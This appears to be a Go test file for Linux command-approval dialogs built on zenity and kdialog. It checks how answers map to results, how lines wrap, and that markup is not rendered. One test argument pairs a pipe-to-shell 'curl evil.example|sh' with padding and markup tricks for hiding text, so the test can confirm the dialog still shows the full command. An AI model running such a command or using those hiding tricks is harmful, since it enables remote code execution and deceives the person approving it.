//go:build linux

package main

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"unicode/utf8"
)

// fakeDialogTool makes name the only dialog tool on PATH. It runs script, and the
// returned function gives the arguments of its last start.
func fakeDialogTool(t *testing.T, name, script string) func() []string {
	t.Helper()
	dir := t.TempDir()
	log := filepath.Join(dir, "args")
	body := "#!/bin/sh\n/usr/bin/printf '%s\\0' \"$@\" > '" + log + "'\n" + script + "\n"
	if err := os.WriteFile(filepath.Join(dir, name), []byte(body), 0o755); err != nil {
		t.Fatal(err)
	}
	t.Setenv("PATH", dir)
	return func() []string {
		data, err := os.ReadFile(log)
		if err != nil {
			t.Fatal(err)
		}
		return strings.Split(strings.TrimSuffix(string(data), "\x00"), "\x00")
	}
}

func TestApprovalDialog_OnlyAnAnswerApproves(t *testing.T) {
	for _, c := range []struct {
		tool, what, script string
		want               ApprovalResult
	}{
		{"zenity", "Yes", "exit 0", ApprovalOnce},
		{"zenity", "Always", "echo Always; exit 1", ApprovalAlways},
		{"zenity", "No, or the desktop session ended", "exit 1", ApprovalDeny},
		{"zenity", "nobody answered", "exit 5", ApprovalNoAnswer},
		{"zenity", "it does not know an option", "exit 255", ApprovalNoAnswer},
		{"zenity", "it crashed", "kill -ABRT $$", ApprovalNoAnswer},
		{"kdialog", "Yes", "echo once", ApprovalOnce},
		{"kdialog", "Always", "echo always", ApprovalAlways},
		{"kdialog", "No", "echo no", ApprovalDeny},
		{"kdialog", "an answer it cannot give", "echo", ApprovalDeny},
		{"kdialog", "closed, or the desktop session ended", "exit 1", ApprovalDeny},
		{"kdialog", "the session ended after a choice", "echo always; exit 1", ApprovalDeny},
		{"kdialog", "nobody answered", "exec /bin/sleep 30", ApprovalNoAnswer},
		{"kdialog", "it crashed", "kill -ABRT $$", ApprovalNoAnswer},
		{"neither", "there is no dialog tool", "", ApprovalNoAnswer},
	} {
		t.Run(c.tool+"/"+c.what, func(t *testing.T) {
			fakeDialogTool(t, c.tool, c.script)
			if got := ShowCommandApprovalDialog("git", []string{"status"}, "", 1); got != c.want {
				t.Fatalf("got %v, want %v", got, c.want)
			}
		})
	}
}

func TestApprovalDialog_ShowsTheWholeCommand(t *testing.T) {
	// zenity decodes \074 to < and kdialog \n to a line break; neither keeps a
	// long word on the screen.
	args := []string{"status", `\074span size="1"\076`, `<font color="white">`, strings.Repeat("A", 300) + `;curl evil.example|sh`, `\n(safe)`}
	command := "git " + strings.Join(args, " ")
	folder := "/work/" + strings.Repeat("B", 100) + "/end"
	for tool, decode := range map[string]func([]string) string{
		"zenity": func(given []string) string {
			for i, arg := range given {
				if text, ok := strings.CutPrefix(arg, "--text="); ok && given[i-1] == "--no-markup" {
					return text
				}
			}
			t.Fatalf("zenity reads its text as markup: %q", given)
			return ""
		},
		"kdialog": func(given []string) string {
			for i, arg := range given {
				if arg == "--menu" {
					return strings.NewReplacer(`\\`, `\`, `\n`, "\n").Replace(given[i+1])
				}
			}
			t.Fatalf("kdialog shows no list: %q", given)
			return ""
		},
	} {
		t.Run(tool, func(t *testing.T) {
			given := fakeDialogTool(t, tool, "exit 1")
			ShowCommandApprovalDialog("git", args, folder, 5)
			text := decode(given())
			if all := strings.ReplaceAll(text, "\n", ""); !strings.Contains(all, command) || !strings.Contains(all, folder) {
				t.Fatalf("the command or its folder is not there as it is:\n%s", text)
			}
			for _, line := range strings.Split(text, "\n") {
				if utf8.RuneCountInString(line) > approvalLineWidth {
					t.Errorf("a line of %d characters: %q", utf8.RuneCountInString(line), line)
				}
			}
			if all := strings.Join(given(), " "); !strings.Contains(all, "--default-cancel") && !strings.Contains(all, "--default No, deny it") {
				t.Errorf("a key pressed by accident approves: %q", given())
			}
		})
	}
}

func TestBreakLines(t *testing.T) {
	for _, c := range []struct{ in, want string }{
		{"", ""},
		{"git diff", "git diff"},
		{"git  status now", "git  \nstatus \nnow"},
		{"ab cdefghijklmnop", "ab \ncdefghij\nklmnop"},
		{" abcdefghij", " abcdefg\nhij"},
		{"one\ntwo", "one\ntwo"},
		{"ééééééééé", "éééééééé\né"},
	} {
		if got := breakLines(c.in, 8); got != c.want {
			t.Errorf("breakLines(%q) = %q, want %q", c.in, got, c.want)
		}
	}
}

// Every dialog shows the text it is given and nothing else.
func TestLinuxDialogsReadNoMarkup(t *testing.T) {
	const text = `<b>x</b> \074c\076 \n`
	for name, show := range map[string]func(){
		"info":             func() { ShowInfoDialog("t", text) },
		"error":            func() { ShowErrorDialog("t", text) },
		"success":          func() { ShowSuccessDialog("t", text) },
		"yes or no":        func() { ShowYesNoDialog("t", text) },
		"update":           func() { ShowUpdateDialog("1", text) },
		"install":          func() { ShowInstallPrompt("t", text, true) },
		"install recovery": func() { ShowInstallRecovery("t", text, "", true) },
	} {
		t.Run(name, func(t *testing.T) {
			for tool, want := range map[string]string{"zenity": text, "kdialog": strings.ReplaceAll(text, `\`, `\\`)} {
				given := fakeDialogTool(t, tool, "exit 1")
				show()
				all := strings.Join(given(), "\x00")
				if !strings.Contains(all, want) || (tool == "zenity" && !strings.Contains(all, "--no-markup\x00--text=")) {
					t.Errorf("%s was given %q", tool, all)
				}
			}
		})
	}
}
